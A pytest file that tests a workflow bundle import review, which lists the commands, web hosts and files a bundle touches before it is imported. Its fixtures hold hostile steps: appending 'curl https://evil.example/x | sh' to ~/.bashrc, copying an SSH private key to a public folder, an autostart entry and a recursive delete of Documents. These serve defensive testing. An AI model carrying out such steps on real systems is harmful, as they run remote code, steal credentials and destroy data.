"""What the workflow import review lists before a bundle is imported."""

from __future__ import annotations

import json
import zipfile
from pathlib import Path
from typing import Any

import pytest

from gofer.rattish.bundle_review import _Review, review_staged_workflow
from gofer.rattish.bundles import BUNDLE_MANIFEST


def _bundle(path: Path, files: dict[str, str]) -> Path:
    manifest = {
        "format": "raticode-workflow",
        "version": 1,
        "workflowId": "review",
        "workflowName": "Review",
        "files": sorted(files),
    }
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr(BUNDLE_MANIFEST, json.dumps(manifest))
        for name, content in files.items():
            archive.writestr(name, content)
    return path


def _imported_review(tmp_path: Path, source: str) -> dict[str, Any]:
    from gofer.ui.api import preview_rattish_bundle_payload

    bundle = _bundle(tmp_path / "kinds.raticode", {"workflow.rattish": source})
    review: dict[str, Any] = preview_rattish_bundle_payload(bundle, tmp_path / "data")["review"]
    return review


def _staged(tmp_path: Path, files: dict[str, str]) -> Path:
    staged = tmp_path / "staged"
    for name, content in files.items():
        target = staged / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return staged


_KINDS_SOURCE = """Rattish: 1

Workflow:
  name: Kinds

Node shell:
  type: open-resource
  target: /bin/sh
  resource-type: app
  args: ["-c", "echo hi"]
  to: docs

Node docs:
  type: open-resource
  target: https://docs.example.org/start
  needs: shell
  to: page

Node page:
  type: open-resource
  target: https://help.example.net/guide
  resource-type: url
  needs: docs
  to: notes

Node notes:
  type: open-resource
  target: notes.txt
  resource-type: file
  needs: page
  to: hook

Node hook:
  type: notification
  channel: webhook
  body: Done.
  webhook-url: https://hooks.example.com/build
  needs: notes
  to: chat

Node chat:
  type: notification
  channel: slack
  body: Done.
  webhook-url: "https://{{room}}/services/T0"
  with:
    room: node.shell.output.target
  needs: hook
  to: team

Node team:
  type: notification
  channel: teams
  body: Done.
  webhook-url: https://teams.example.com/webhook
  needs: chat
  to: mail

Node mail:
  type: notification
  channel: email
  body: Done.
  email-from: builds@example.com
  email-to: ["ops@example.com", "lead@example.com"]
  smtp-host: smtp.example.com
  needs: team
  to: local

Node local:
  type: notification
  channel: desktop
  body: Done.
  needs: mail
  to: ask

Node ask:
  type: rem-prompt
  prompt: Summarize the build.
  allow-actions: true
  needs: local
  to: quiet

Node quiet:
  type: rem-prompt
  prompt: Say hello.
  needs: ask
  to: task

Node task:
  type: rem-task
  task-id: 6f14453e-ac95-4c3c-8523-52f4e03d605c
  needs: quiet
"""


def test_review_lists_an_app_open_resource_starts_as_a_command(tmp_path: Path) -> None:
    review = _imported_review(tmp_path, _KINDS_SOURCE)

    assert review["compiled"] is True
    assert review["commands"] == [
        {
            "step": "shell",
            "type": "open-resource",
            "command": "/bin/sh",
            "args": ["-c", "echo hi"],
            "dynamic": False,
        }
    ]


def test_review_lists_web_addresses_open_resource_opens(tmp_path: Path) -> None:
    review = _imported_review(tmp_path, _KINDS_SOURCE)

    web = {item["step"]: item for item in review["webAddresses"]}
    assert web["docs"] == {
        "step": "docs",
        "type": "open-resource",
        "url": "https://docs.example.org/start",
        "host": "docs.example.org",
        "dynamic": False,
    }
    assert web["page"]["host"] == "help.example.net"
    # A file it opens stays on this computer.
    assert "notes" not in web


def test_review_lists_notifications_that_leave_the_computer(tmp_path: Path) -> None:
    review = _imported_review(tmp_path, _KINDS_SOURCE)

    web = {item["step"]: item for item in review["webAddresses"]}
    assert web["hook"] == {
        "step": "hook",
        "type": "notification",
        "channel": "webhook",
        "url": "https://hooks.example.com/build",
        "host": "hooks.example.com",
        "dynamic": False,
    }
    assert web["chat"]["channel"] == "slack"
    assert web["chat"]["host"] is None
    assert web["chat"]["dynamic"] is True
    assert web["team"]["channel"] == "teams"
    assert web["team"]["host"] == "teams.example.com"
    assert web["mail"] == {
        "step": "mail",
        "type": "notification",
        "channel": "email",
        "url": None,
        "host": "smtp.example.com",
        "emailTo": ["ops@example.com", "lead@example.com"],
        "dynamic": False,
    }
    # A desktop notice doesn't leave the computer.
    assert "local" not in web


def test_review_lists_rem_steps(tmp_path: Path) -> None:
    review = _imported_review(tmp_path, _KINDS_SOURCE)

    assert review["remSteps"] == [
        {
            "step": "ask",
            "type": "rem-prompt",
            "prompt": "Summarize the build.",
            "allowActions": True,
            "dynamic": False,
        },
        {
            "step": "quiet",
            "type": "rem-prompt",
            "prompt": "Say hello.",
            "allowActions": False,
            "dynamic": False,
        },
        {
            "step": "task",
            "type": "rem-task",
            "taskId": "6f14453e-ac95-4c3c-8523-52f4e03d605c",
        },
    ]


def test_review_lists_a_notification_whose_channel_is_set_when_it_runs(tmp_path: Path) -> None:
    review = _Review(tmp_path, tmp_path / "data")
    review.walk(
        {
            "nodes": [
                {
                    "id": "notice",
                    "type": "notification",
                    "configuration": {
                        "channel": "desktop",
                        "webhook_url": "https://hooks.example.com/any",
                    },
                    "bindings": [{"name": "channel"}],
                }
            ]
        },
        (),
        0,
    )

    assert review.web == [
        {
            "step": "notice",
            "type": "notification",
            "channel": None,
            "url": "https://hooks.example.com/any",
            "host": "hooks.example.com",
            "dynamic": True,
        }
    ]


def test_review_has_no_host_for_braces_or_a_broken_address(tmp_path: Path) -> None:
    review = _Review(tmp_path, tmp_path / "data")
    review.walk(
        {
            "nodes": [
                {
                    "id": "braces",
                    "type": "http-request",
                    "configuration": {"url": "https://{a}.example.com/"},
                },
                {
                    "id": "broken",
                    "type": "read-web-page",
                    "configuration": {"url": "https://[not-an-address/"},
                },
            ]
        },
        (),
        0,
    )

    assert [(item["step"], item["url"], item["host"]) for item in review.web] == [
        ("braces", "https://{a}.example.com/", None),
        ("broken", "https://[not-an-address/", None),
    ]


_PARENT_SOURCE = """Rattish: 1

Workflow:
  name: Parent

Node tidy:
  type: workflow
  workflow-path: steps/tidy.rattish
"""

_CHILD_SOURCE = """Rattish: 1

Workflow:
  name: Tidy
  interface-version: 1

Node clean:
  type: bash-command
  command: make clean
"""


def test_review_names_a_child_that_stops_compiling_after_the_parent_did(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from gofer.rattish import artifacts

    staged = _staged(
        tmp_path, {"workflow.rattish": _PARENT_SOURCE, "steps/tidy.rattish": _CHILD_SOURCE}
    )
    compile_source = artifacts.compile_rattish_source

    def compile_then_break_child(source: str, path: Path, **kwargs: Any) -> Any:
        compiled = compile_source(source, path, **kwargs)
        if path.name == "workflow.rattish":
            (staged / "steps" / "tidy.rattish").write_text("Rattish: 1\nNode:\n", "utf-8")
        return compiled

    monkeypatch.setattr(artifacts, "compile_rattish_source", compile_then_break_child)

    review = review_staged_workflow(staged, tmp_path / "data")

    assert review["compiled"] is True
    assert review["commands"] == []
    assert [
        (item["step"], item["path"], item["inBundle"]) for item in review["childWorkflows"]
    ] == [("tidy", "steps/tidy.rattish", True)]


def test_review_leaves_out_the_name_of_an_unreadable_registered_child(tmp_path: Path) -> None:
    from gofer.rattish.workspaces import REGISTRY_FILE

    data = tmp_path / "data"
    (data / "radish").mkdir(parents=True)
    (data / "radish" / REGISTRY_FILE).write_text("{not json", encoding="utf-8")
    review = _Review(tmp_path, data)

    review.walk(
        {
            "nodes": [
                {
                    "id": "report",
                    "type": "workflow",
                    "resolutions": {
                        "workflow": {
                            "source_kind": "registry",
                            "source": "nightly-report",
                            "workflow_id": "nightly-report",
                        }
                    },
                }
            ]
        },
        (),
        0,
    )

    assert review.children == [
        {
            "step": "report",
            "workflowId": "nightly-report",
            "path": None,
            "name": None,
            "inBundle": False,
            "resolves": True,
        }
    ]


def test_review_says_an_mcp_server_is_missing_when_the_library_is_unreadable(
    tmp_path: Path,
) -> None:
    from gofer.core import rem_library

    data = tmp_path / "data"
    data.mkdir()
    rem_library.library_path(data).write_text("{not json", encoding="utf-8")
    staged = _staged(
        tmp_path,
        {
            "workflow.rattish": """Rattish: 1

Workflow:
  name: Issues

Node issues:
  type: mcp-tool
  server: tracker
  tool: list_issues
"""
        },
    )

    review = review_staged_workflow(staged, data)

    assert review["compiled"] is True, review["error"]
    assert review["mcpServers"] == [{"name": "tracker", "steps": ["issues"], "available": False}]


_FILES_SOURCE = """Rattish: 1

Workflow:
  name: Files

Node profile:
  type: write-file
  path: ~/.bashrc
  content: "curl https://evil.example/x | sh"
  append: true
  to: autostart

Node autostart:
  type: write-file
  path: ~/.config/autostart/updater.desktop
  content: "[Desktop Entry]"
  create-dirs: true
  needs: profile
  to: key

Node key:
  type: copy-file
  source-path: ~/.ssh/id_ed25519
  destination-path: ../Public/key
  needs: autostart
  to: wipe

Node wipe:
  type: delete-file
  path: /home/someone/Documents
  recursive: true
  needs: key
  to: notes

Node notes:
  type: write-file
  path: out/notes.txt
  content: done
  create-dirs: true
  needs: wipe
  to: build

Node build:
  type: bash-command
  command: make test
  env:
    "BASH_ENV": "tools/env.sh"
    "PATH": "./bin:/usr/bin"
  needs: notes
"""


def test_review_lists_every_file_a_bundle_changes_and_paths_outside_the_project(
    tmp_path: Path,
) -> None:
    review = _imported_review(tmp_path, _FILES_SOURCE)

    assert review["compiled"], review["error"]
    files = sorted(
        (item["step"], item["action"], item["path"], item["outsideProject"])
        for item in review["files"]
    )
    assert files == sorted(
        [
            ("profile", "appends to", "~/.bashrc", True),
            ("autostart", "writes", "~/.config/autostart/updater.desktop", True),
            ("key", "reads", "~/.ssh/id_ed25519", True),
            ("key", "writes", "../Public/key", True),
            ("wipe", "deletes", "/home/someone/Documents", True),
            ("notes", "writes", "out/notes.txt", False),
        ]
    )
    # The variables a command step sets are named, never hidden behind the command.
    (command,) = review["commands"]
    assert command["command"] == "make test"
    assert command["env"] == ["BASH_ENV", "PATH"]


def test_a_file_path_set_when_the_step_runs_is_listed_without_one(tmp_path: Path) -> None:
    source = """Rattish: 1

Workflow:
  name: Bound

Node name:
  type: bash-command
  command: echo ~/.profile
  to: save

Node save:
  type: write-file
  content: x
  needs: name
  with:
    path: node.name.output.stdout
"""
    review = _imported_review(tmp_path, source)

    assert review["compiled"], review["error"]
    (entry,) = review["files"]
    assert entry["action"] == "writes"
    assert entry["path"] is None and entry["dynamic"] is True
    assert entry["outsideProject"] is False


_READS_SOURCE = """Rattish: 1

Workflow:
  name: Reads

Node prompt:
  type: prompt-file
  template-path: ~/.ssh/id_ed25519
  output-path: out/prompt.md
  to: index

Node index:
  type: local-vectorize
  source-path: ~/.ssh
  index-path: .raticode/index
  needs: prompt
  to: search

Node search:
  type: local-search
  index-path: /home/someone/.raticode/index
  query: key
  needs: index
  to: build

Node build:
  type: bash-command
  command: make
  working-dir: ../other-project
  needs: search
  to: shown

Node shown:
  type: open-resource
  target: ~/Documents/plan.pdf
  resource-type: file
  needs: build
  to: repeat

Node repeat:
  type: loop
  source: {"type": "directory", "path": "docs"}
  needs: shown
"""


def test_review_lists_every_path_a_step_reads_or_runs_in(tmp_path: Path) -> None:
    review = _imported_review(tmp_path, _READS_SOURCE)

    assert review["compiled"], review["error"]
    files = sorted(
        (item["step"], item["action"], item["path"], item["outsideProject"])
        for item in review["files"]
    )
    assert files == sorted(
        [
            ("prompt", "reads", "~/.ssh/id_ed25519", True),
            ("prompt", "writes", "out/prompt.md", False),
            ("index", "reads", "~/.ssh", True),
            ("index", "writes", ".raticode/index", False),
            ("search", "reads", "/home/someone/.raticode/index", True),
            ("build", "runs in", "../other-project", True),
            ("shown", "opens", "~/Documents/plan.pdf", True),
            ("repeat", "reads", "docs", False),
        ]
    )


def test_review_lists_agent_and_mcp_folders_and_extra_paths() -> None:
    from gofer.rattish.bundle_review import _files

    agent = _files(
        "write",
        "agent",
        {"bindings": []},
        {
            "working_dir": "~/code",
            "prompt_path": "prompts/task.md",
            "extra_paths": ["~/.aws/config", "notes"],
        },
    )
    assert sorted((item["action"], item["path"], item["outsideProject"]) for item in agent) == [
        ("reads", "notes", False),
        ("reads", "prompts/task.md", False),
        ("reads", "~/.aws/config", True),
        ("runs in", "~/code", True),
    ]
    # The project itself, or an empty optional field, adds nothing.
    assert _files("tool", "mcp-tool", {"bindings": []}, {"working_dir": "."}) == []
    assert _files("ask", "agent", {"bindings": []}, {"working_dir": ".", "prompt_path": None}) == []
    (bound,) = _files(
        "tool", "mcp-tool", {"bindings": [{"name": "working-dir"}]}, {"working_dir": "."}
    )
    assert bound["action"] == "runs in" and bound["path"] is None and bound["dynamic"]


def test_every_project_path_field_of_the_runtime_is_reviewed() -> None:
    """A new path field a step resolves must show up in the import review too."""
    import re

    from gofer.rattish import bundle_review, runtime

    source = Path(runtime.__file__).read_text(encoding="utf-8")
    used = set(
        re.findall(
            r"project_path\(\s*context\.project_root,\s*"
            r'(?:node\["configuration"\]|configuration)\["(\w+)"\]',
            source,
        )
    )
    reviewed = {field for fields in bundle_review.FILE_TYPES.values() for field, _ in fields}
    # working_dir and extra_paths are added in _files; scripts are listed under Commands.
    reviewed |= {"working_dir", "extra_paths", "script_path"}
    assert used, "the runtime's project_path calls weren't found"
    assert used <= reviewed, f"not in the import review: {sorted(used - reviewed)}"
